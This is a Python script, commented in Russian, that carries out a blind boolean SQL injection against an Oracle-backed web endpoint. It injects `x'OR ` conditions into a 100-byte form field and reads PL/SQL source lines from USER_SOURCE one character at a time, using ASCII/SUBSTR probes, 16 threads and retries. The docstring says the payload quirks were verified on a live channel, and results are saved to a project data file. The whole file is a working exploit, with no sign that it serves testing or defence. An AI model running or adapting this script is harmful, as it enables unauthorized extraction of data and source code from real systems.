"""Чтение строки исходника слепым каналом — с учётом ограничений.

Что важно и проверено на живом канале:

* в значении параметра обязателен пробел после OR: `x'OR ` работает,
  `x'OR` всегда даёт ложь — условие без пробела не доходит до базы;
* номер LINE не уникален (в одной схеме 32 объекта содержат строку 136),
  поэтому адрес строки — это пара (LINE, токен), и пара обязана быть
  единственной: скалярный подзапрос при нескольких строках падает
  ORA-01427;
* лимит поля — 100 байт на всё значение, поэтому длинный адрес не
  помещается вместе с пробой символа: адрес по имени объекта короче
  (`NAME='X' AND LINE=n`), а токен подбирается под лимит;
* сильная параллельность (48 потоков) перегружает эндпоинт — часть
  ответов приходит без маркера, и позиция молча теряется. Здесь потоков
  16, а у каждой пробы три попытки.

    python3 src_read3.py name 136 DBMS_SESSION
    python3 src_read3.py text 136 DBMS_SESSION 30 110
    python3 src_read3.py textname ANS02001 136 1 120
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import inventory  # noqa: E402
from rpc import build_frame, session_request  # noqa: E402

inventory.GATE.rate = 300.0

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100            # значение поля ограничено 100 байтами: 101 уже отбрасывается
WORKERS = 16
ATTEMPTS = 3

# Порядок кодов: пробел и заглавные буквы идут первыми — в исходнике
# PL/SQL преобладают они.
COMMON = (
    [32] + list(range(65, 91)) +
    [95, 40, 41, 44, 46, 39, 58, 61, 45, 62, 43, 42, 59, 33, 10, 9] +
    list(range(48, 58)) + list(range(97, 123))
)


def payload_len(cond):
    return len(PREFIX + cond + SUFFIX)


def truth(cond, attempts=ATTEMPTS, timeout=45):
    value = PREFIX + cond + SUFFIX
    if len(value) > LIMIT:
        raise ValueError('условие не помещается в лимит поля (%d B)' % len(value))
    last = None
    for _ in range(attempts):
        try:
            frame = build_frame('Тест Тест Тест', value)
            st, data, _ = session_request(frame, timeout=timeout)
            if st != 200:
                last = 'статус %s' % st
                continue
            return b'//OK[' in data
        except Exception as exc:  # noqa: BLE001
            last = exc
    raise RuntimeError('условие не проверено (%s)' % last)


def inner_text(line, token):
    return "(SELECT TEXT FROM USER_SOURCE WHERE LINE=%d AND INSTR(TEXT,'%s')!=0)" % (line, token)


def inner_name(line, token):
    return "(SELECT NAME FROM USER_SOURCE WHERE LINE=%d AND INSTR(TEXT,'%s')!=0)" % (line, token)


def inner_by_name(name, line):
    return "(SELECT TEXT FROM USER_SOURCE WHERE NAME='%s' AND LINE=%d)" % (name, line)


def fit_token(builder, line, token):
    """Самая длинная часть токена, при которой помещается проба символа."""
    for size in range(len(token), 1, -1):
        frag = token[:size]
        cond = 'ASCII(SUBSTR(%s,1))=65' % (builder(line, frag))
        if payload_len(cond) <= LIMIT:
            return frag
    raise ValueError('токен не помещается в лимит поля')


def unique(line, token):
    """Единственна ли пара (LINE, токен)."""
    inner = inner_text(line, token)
    cond = 'INSTR(%s,%s)!=0' % (inner, "'" + token[:4] + "'")
    if payload_len(cond) > LIMIT:
        return None
    return truth(cond)


def read_positions(inner, start=1, stop=120):
    """Символы по позициям: волна — позиции × восемь кодов."""
    chars = {}
    stats = {'probes': 0, 'errors': 0}

    def probe_eq(pos, code):
        cond = 'ASCII(SUBSTR(%s,%d))=%d' % (inner, pos, code)
        if payload_len(cond) > LIMIT:
            return None
        inventory.GATE.wait()
        stats['probes'] += 1
        try:
            return code if truth(cond) else None
        except Exception:  # noqa: BLE001
            stats['errors'] += 1
            return None

    def probe_null(pos):
        cond = 'SUBSTR(%s,%d) IS NULL' % (inner, pos)
        if payload_len(cond) > LIMIT:
            return False
        inventory.GATE.wait()
        stats['probes'] += 1
        try:
            return truth(cond)
        except Exception:  # noqa: BLE001
            stats['errors'] += 1
            return False

    order = COMMON + [c for c in range(32, 127) if c not in COMMON]
    with ThreadPoolExecutor(max_workers=WORKERS) as pool:
        pending = list(range(start, stop + 1))
        for begin in range(0, len(order), 8):
            chunk = order[begin:begin + 8]
            tasks = [(pos, code) for pos in pending for code in chunk]
            results = list(pool.map(lambda t: probe_eq(*t), tasks))
            found = {}
            for (pos, code), res in zip(tasks, results):
                if res is not None and pos not in found:
                    found[pos] = res
            chars.update(found)
            pending = [p for p in pending if p not in found]
            if not pending:
                break
            # конец строки определяется по первой незакрытой позиции: за концом
            # строки символов нет у всех позиций сразу, и любая из них
            # не означает, что строка закончилась
            if probe_null(pending[0]):
                break
    text = ''.join(chr(chars[p]) for p in sorted(chars))
    return text, stats


def main():
    mode = sys.argv[1]
    out = {'mode': mode}
    if mode == 'name':
        line, token = int(sys.argv[2]), sys.argv[3]
        frag = fit_token(inner_name, line, token)
        inner = inner_name(line, frag)
        text, stats = read_positions(inner, 1, 40)
        out.update({'line': line, 'token': token, 'fragment': frag, 'name': text,
                    'unique': unique(line, frag), 'stats': stats})
        print('объект: %r (фрагмент %r, уникально: %s)' % (text, frag, out['unique']))
    elif mode == 'text':
        line, token = int(sys.argv[2]), sys.argv[3]
        start = int(sys.argv[4]) if len(sys.argv) > 4 else 1
        stop = int(sys.argv[5]) if len(sys.argv) > 5 else 120
        frag = fit_token(inner_text, line, token)
        inner = inner_text(line, frag)
        text, stats = read_positions(inner, start, stop)
        out.update({'line': line, 'token': token, 'fragment': frag, 'start': start,
                    'stop': stop, 'text': text, 'stats': stats})
        print(repr(text))
    elif mode == 'textfrag':
        line, frag = int(sys.argv[2]), sys.argv[3]
        start = int(sys.argv[4]) if len(sys.argv) > 4 else 1
        stop = int(sys.argv[5]) if len(sys.argv) > 5 else 120
        inner = inner_text(line, frag)
        text, stats = read_positions(inner, start, stop)
        out.update({'line': line, 'fragment': frag, 'start': start,
                    'stop': stop, 'text': text, 'stats': stats})
        print(repr(text))
    elif mode == 'textname':
        name, line = sys.argv[2], int(sys.argv[3])
        start = int(sys.argv[4]) if len(sys.argv) > 4 else 1
        stop = int(sys.argv[5]) if len(sys.argv) > 5 else 120
        inner = inner_by_name(name, line)
        text, stats = read_positions(inner, start, stop)
        out.update({'name': name, 'line': line, 'start': start, 'stop': stop,
                    'text': text, 'stats': stats})
        print(repr(text))
    else:
        print(__doc__)
        return

    path = '/vercel/share/v0-project/data/grp/src_read3.json'
    store = {}
    if os.path.exists(path):
        try:
            with open(path, encoding='utf-8') as fh:
                store = json.load(fh)
        except ValueError:
            store = {}
    store['%s:%s' % (mode, '_'.join(sys.argv[2:]))] = out
    with open(path, 'w', encoding='utf-8') as fh:
        json.dump(store, fh, ensure_ascii=False, indent=1)


if __name__ == '__main__':
    main()
